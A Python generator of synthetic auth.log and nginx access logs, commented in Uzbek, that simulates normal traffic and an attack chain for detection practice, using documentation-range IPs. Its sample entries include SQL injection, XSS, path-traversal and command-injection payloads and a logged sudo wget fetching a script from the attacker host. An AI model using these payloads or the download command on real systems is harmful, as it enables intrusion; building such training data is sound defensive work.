"""Namuna loglar generatori: oddiy trafik + bitta hujumchining to'liq hujum zanjiri.
IP manzillar hujjatlashtirish diapazonlaridan (RFC 5737) olingan - real emas."""
import random
from datetime import datetime, timedelta

random.seed(7)
DAY = datetime(2026, 12, 10, 0, 0, 0)
ATTACKER = "203.0.113.66"      # asosiy hujumchi: skan -> web hujum -> SSH brute-force -> kirish -> sudo
SPRAYER = "198.51.100.23"      # password spraying (ko'p login, kam urinish)
SCANNER = "198.51.100.140"     # faqat katalog brute-force (gobuster)
USERS_OK = ["192.0.2.10", "192.0.2.11", "192.0.2.25", "10.0.0.5", "10.0.0.8", "10.0.0.12"]

auth, web = [], []

def syslog(ts, msg, pid=None):
    pid = pid or random.randint(1000, 9999)
    auth.append((ts, f"{ts.strftime('%b %d %H:%M:%S')} srv-web01 {msg.replace('{pid}', str(pid))}"))

def nginx(ts, ip, method, path, status, size, ua):
    web.append((ts, f'{ip} - - [{ts.strftime("%d/%b/%Y:%H:%M:%S")} +0500] "{method} {path} HTTP/1.1" {status} {size} "-" "{ua}"'))

BROWSERS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0",
]
PAGES = ["/", "/about", "/news", "/news/12", "/news/15", "/contact", "/static/app.js", "/static/style.css", "/img/logo.png", "/api/products?page=1", "/api/products?page=2", "/login"]

# --- oddiy kun: legit web trafik va admin SSH kirishlari
for _ in range(900):
    ts = DAY + timedelta(seconds=random.randint(6 * 3600, 23 * 3600))
    ip = random.choice(USERS_OK + [f"192.0.2.{random.randint(30, 200)}" for _ in range(3)])
    p = random.choice(PAGES)
    st = 200 if random.random() > 0.04 else 404
    nginx(ts, ip, "POST" if p == "/login" and random.random() < .3 else "GET", p, st, random.randint(300, 24000), random.choice(BROWSERS))

for h, user, ip in [(8, "admin", "10.0.0.5"), (9, "bexruz", "10.0.0.8"), (13, "admin", "10.0.0.5"), (17, "bexruz", "10.0.0.8")]:
    ts = DAY + timedelta(hours=h, minutes=random.randint(0, 50), seconds=random.randint(0, 59))
    syslog(ts, f"sshd[{{pid}}]: Accepted publickey for {user} from {ip} port {random.randint(40000, 60000)} ssh2")
    syslog(ts + timedelta(minutes=3), f"sudo:    {user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx")
# bir-ikkita tasodifiy xato (normal holat, alert bo'lmasligi kerak)
syslog(DAY + timedelta(hours=10, minutes=4), "sshd[{pid}]: Failed password for bexruz from 10.0.0.8 port 51122 ssh2")
syslog(DAY + timedelta(hours=10, minutes=5), "sshd[{pid}]: Failed password for bexruz from 10.0.0.12 port 51123 ssh2")

# --- 1) Hujumchi: razvedka (nikto) 02:10
t = DAY + timedelta(hours=2, minutes=10)
for p in ["/", "/robots.txt", "/.env", "/.git/config", "/wp-admin/", "/phpmyadmin/", "/server-status", "/backup.zip", "/admin/", "/config.php.bak", "/db.sql"]:
    t += timedelta(seconds=random.randint(1, 3))
    nginx(t, ATTACKER, "GET", p, 200 if p in ["/", "/robots.txt", "/admin/"] else 404, random.randint(150, 900), "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:map_codes)")

# --- 2) Web exploit urinishlari 02:25 (sqlmap, XSS, LFI, buyruq inyeksiyasi)
t = DAY + timedelta(hours=2, minutes=25)
attacks = [
    "/api/products?id=1%27%20OR%20%271%27%3D%271", "/api/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users--",
    "/api/products?id=1%20AND%20SLEEP(5)", "/api/products?id=1%27%20AND%20(SELECT%201%20FROM%20information_schema.tables)--",
    "/news?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", "/news?q=%3Csvg%20onload%3Dalert(1)%3E",
    "/download?file=../../../../etc/passwd", "/download?file=..%2F..%2F..%2Fproc%2Fself%2Fenviron",
    "/ping?host=127.0.0.1;cat%20/etc/passwd", "/ping?host=127.0.0.1%20%26%26%20whoami",
]
for i, p in enumerate(attacks * 2):
    t += timedelta(seconds=random.randint(2, 9))
    status = 200 if "UNION" in p and i < len(attacks) else random.choice([400, 403, 500, 404])
    nginx(t, ATTACKER, "GET", p, status, 5400 if status == 200 else 210, "sqlmap/1.8.11#stable (https://sqlmap.org)")

# --- 3) SSH brute-force 03:00 -> 4) muvaffaqiyatli kirish -> 5) sudo bash
t = DAY + timedelta(hours=3)
for u in ["root"] * 25 + ["admin"] * 15 + ["deploy"] * 18:
    t += timedelta(seconds=random.randint(1, 4))
    inv = "invalid user " if u == "admin" and False else ""
    syslog(t, f"sshd[{{pid}}]: Failed password for {inv}{u} from {ATTACKER} port {random.randint(30000, 65000)} ssh2")
t += timedelta(seconds=3)
syslog(t, f"sshd[{{pid}}]: Accepted password for deploy from {ATTACKER} port 44123 ssh2")
syslog(t + timedelta(minutes=2), "sudo:   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash")
syslog(t + timedelta(minutes=4), "sudo:   deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/wget http://203.0.113.66/x.sh -O /tmp/x.sh")

# --- Password spraying 05:40: ko'p turli login, har biriga 1-2 urinish
t = DAY + timedelta(hours=5, minutes=40)
for u in ["oracle", "test", "ubuntu", "postgres", "git", "ftpuser", "guest", "support", "user", "dev"]:
    t += timedelta(seconds=random.randint(5, 20))
    syslog(t, f"sshd[{{pid}}]: Invalid user {u} from {SPRAYER} port {random.randint(30000, 65000)}")
    syslog(t + timedelta(seconds=1), f"sshd[{{pid}}]: Failed password for invalid user {u} from {SPRAYER} port {random.randint(30000, 65000)} ssh2")

# --- Katalog brute-force 14:20 (gobuster): ko'p 404
t = DAY + timedelta(hours=14, minutes=20)
for w in ["admin", "test", "old", "dev", "api2", "private", "uploads", "tmp", "secret", "panel", "cms", "portal", "staff", "logs", "data",
          "files", "archive", "beta", "stage", "internal", "hidden", "manage", "dashboard", "console", "install"]:
    t += timedelta(milliseconds=random.randint(300, 1500))
    nginx(t, SCANNER, "GET", f"/{w}", 404, 162, "gobuster/3.6")

for name, rows in [("auth.log", auth), ("access.log", web)]:
    rows.sort(key=lambda r: r[0])
    with open(f"samples/{name}", "w") as f:
        f.write("\n".join(r[1] for r in rows) + "\n")
    print(name, len(rows))
